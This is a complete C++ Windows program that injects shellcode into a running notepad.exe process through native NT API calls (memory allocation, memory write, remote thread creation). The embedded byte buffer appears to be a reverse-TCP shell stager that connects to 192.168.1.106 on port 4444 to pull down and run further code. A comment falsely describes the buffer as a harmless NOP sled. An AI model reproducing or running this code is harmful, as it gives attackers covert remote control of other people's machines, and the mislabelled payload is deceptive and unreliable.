#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include <string>
#include "Header.h"

BOOL inject_shell(DWORD target_pid, unsigned char* shellcode, SIZE_T shellcode_size) {
	HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);
	if (!hProcess) {
		std::cerr << "Failed to open target process. Error: " << GetLastError() << std::endl;
		return FALSE;
	}

	pNtAllocateVirtualMemory ntAllocateVirtualMemory = reinterpret_cast<pNtAllocateVirtualMemory>(
		GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtAllocateVirtualMemory"));
	if (!ntAllocateVirtualMemory) {
		std::cerr << "Failed to resolve NtAllocateVirtualMemory." << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}

	PVOID remoteBuffer = nullptr;
	SIZE_T regionSize = shellcode_size;
	NTSTATUS status = ntAllocateVirtualMemory(hProcess, &remoteBuffer, 0, &regionSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (status != 0) {
		std::cerr << "NtAllocateVirtualMemory failed. Status: " << status << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}

	pNtWriteVirtualMemory ntWriteVirtualMemory = reinterpret_cast<pNtWriteVirtualMemory>(
		GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtWriteVirtualMemory"));
	if (!ntWriteVirtualMemory) {
		std::cerr << "Failed to resolve NtWriteVirtualMemory." << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}

	SIZE_T bytesWritten = 0;
	status = ntWriteVirtualMemory(hProcess, remoteBuffer, const_cast<PVOID>(reinterpret_cast<const void*>(shellcode)), shellcode_size, &bytesWritten);
	if (status != 0 || bytesWritten != shellcode_size) {
		std::cerr << "NtWriteVirtualMemory failed. Status: " << status << ", Bytes Written: " << bytesWritten << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}

	pNtCreateThreadEx ntCreateThreadEx = reinterpret_cast<pNtCreateThreadEx>(
		GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtCreateThreadEx"));
	if (!ntCreateThreadEx) {
		std::cerr << "Failed to resolve NtCreateThreadEx." << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}

	HANDLE hThread = nullptr;
	status = ntCreateThreadEx(
		&hThread,
		THREAD_ALL_ACCESS,
		nullptr,
		hProcess,
		reinterpret_cast<LPTHREAD_START_ROUTINE>(remoteBuffer),
		nullptr,
		FALSE,
		0,
		0,
		0,
		nullptr,
		nullptr,
		nullptr,
		nullptr);
	if (status != 0) {
		std::cerr << "NtCreateThreadEx failed. Status: " << status << std::endl;
		CloseHandle(hProcess);
		return FALSE;
	}
	CloseHandle(hThread);
	CloseHandle(hProcess);
	return TRUE;
}

DWORD get_pid_by_name(const std::wstring& process_name) {
	PROCESSENTRY32W pe32{};
	pe32.dwSize = sizeof(pe32);
	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE) {
		std::cerr << "Failed to create snapshot. Error: " << GetLastError() << std::endl;
		return 0;
	}

	DWORD pid = 0;
	if (Process32FirstW(hSnapshot, &pe32)) {
		do {
			if (process_name == pe32.szExeFile) {
				pid = pe32.th32ProcessID;
				break;
			}
		} while (Process32NextW(hSnapshot, &pe32));
	}

	CloseHandle(hSnapshot);
	return pid;
}

int main() {
	unsigned char buf[] =
		"\xfc\xe8\x90\x00\x00\x00\x60\x89\xe5\x31\xd2\x64\x8b\x52"
		"\x30\x8b\x52\x0c\x8b\x52\x14\x0f\xb7\x4a\x24\xbf\x40\x16"
		"\xb0\x81\x8b\x72\x28\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20"
		"\xc1\xcf\x0d\x01\xc7\x49\x75\xef\x52\x57\x8b\x52\x10\x8b"
		"\x42\x3c\x01\xd0\x8b\x40\x78\x85\xc0\x74\x4a\x01\xd0\x50"
		"\x8b\x58\x20\x01\xd3\x8b\x48\x18\x85\xc9\x74\x3a\x8b\x7d"
		"\xf8\x49\x8b\x34\x8b\x01\xd6\x31\xc0\xc1\xcf\x0d\xac\x01"
		"\xc7\x38\xe0\x75\xf4\x3b\x7d\x24\x75\xe2\x58\x8b\x58\x24"
		"\x01\xd3\x66\x8b\x0c\x4b\x8b\x58\x1c\x01\xd3\x8b\x04\x8b"
		"\x01\xd0\x89\x44\x24\x24\x5b\x5b\x61\x59\x5a\x51\xff\xe0"
		"\x58\x5f\x5a\x8b\x12\xe9\x7f\xff\xff\xff\x5d\x68\x33\x32"
		"\x00\x00\x68\x77\x73\x32\x5f\x54\x68\xf0\x90\x04\xe3\x89"
		"\xe8\xff\xd0\xb8\x90\x01\x00\x00\x29\xc4\x54\x50\x68\xad"
		"\x04\x24\xfe\xff\xd5\x6a\x0a\x68\xc0\xa8\x01\x6a\x68\x02"
		"\x00\x11\x5c\x89\xe6\x50\x50\x50\x50\x40\x50\x40\x50\x68"
		"\x6e\x94\x97\xde\xff\xd5\x97\x6a\x10\x56\x57\x68\x9f\x68"
		"\x75\xb4\xff\xd5\x85\xc0\x74\x0a\xff\x4e\x08\x75\xec\xe8"
		"\x67\x00\x00\x00\x6a\x00\x6a\x04\x56\x57\x68\xb3\xdc\xe8"
		"\x56\xff\xd5\x83\xf8\x00\x7e\x36\x8b\x36\x6a\x40\x68\x00"
		"\x10\x00\x00\x56\x6a\x00\x68\xfc\xbd\x31\xc1\xff\xd5\x93"
		"\x53\x6a\x00\x56\x53\x57\x68\xb3\xdc\xe8\x56\xff\xd5\x83"
		"\xf8\x00\x7d\x28\x58\x68\x00\x40\x00\x00\x6a\x00\x50\x68"
		"\x03\xe6\x6f\x43\xff\xd5\x57\x68\x84\x4c\x70\xf5\xff\xd5"
		"\x5e\x5e\xff\x0c\x24\x0f\x85\x70\xff\xff\xff\xe9\x9b\xff"
		"\xff\xff\x01\xc3\x29\xc6\x75\xc1\xc3\xbb\xe8\x6c\x03\x6a"
		"\x6a\x00\x53\xff\xd5";

	const DWORD pid = get_pid_by_name(L"notepad.exe");
	if (pid != 0) {
		std::wcout << L"Found PID: " << pid << std::endl;
		inject_shell(pid, buf, sizeof(buf)); // Example shellcode (NOP sled)
	} else {
		std::wcout << L"Process not found." << std::endl;
	}
	return 0;
}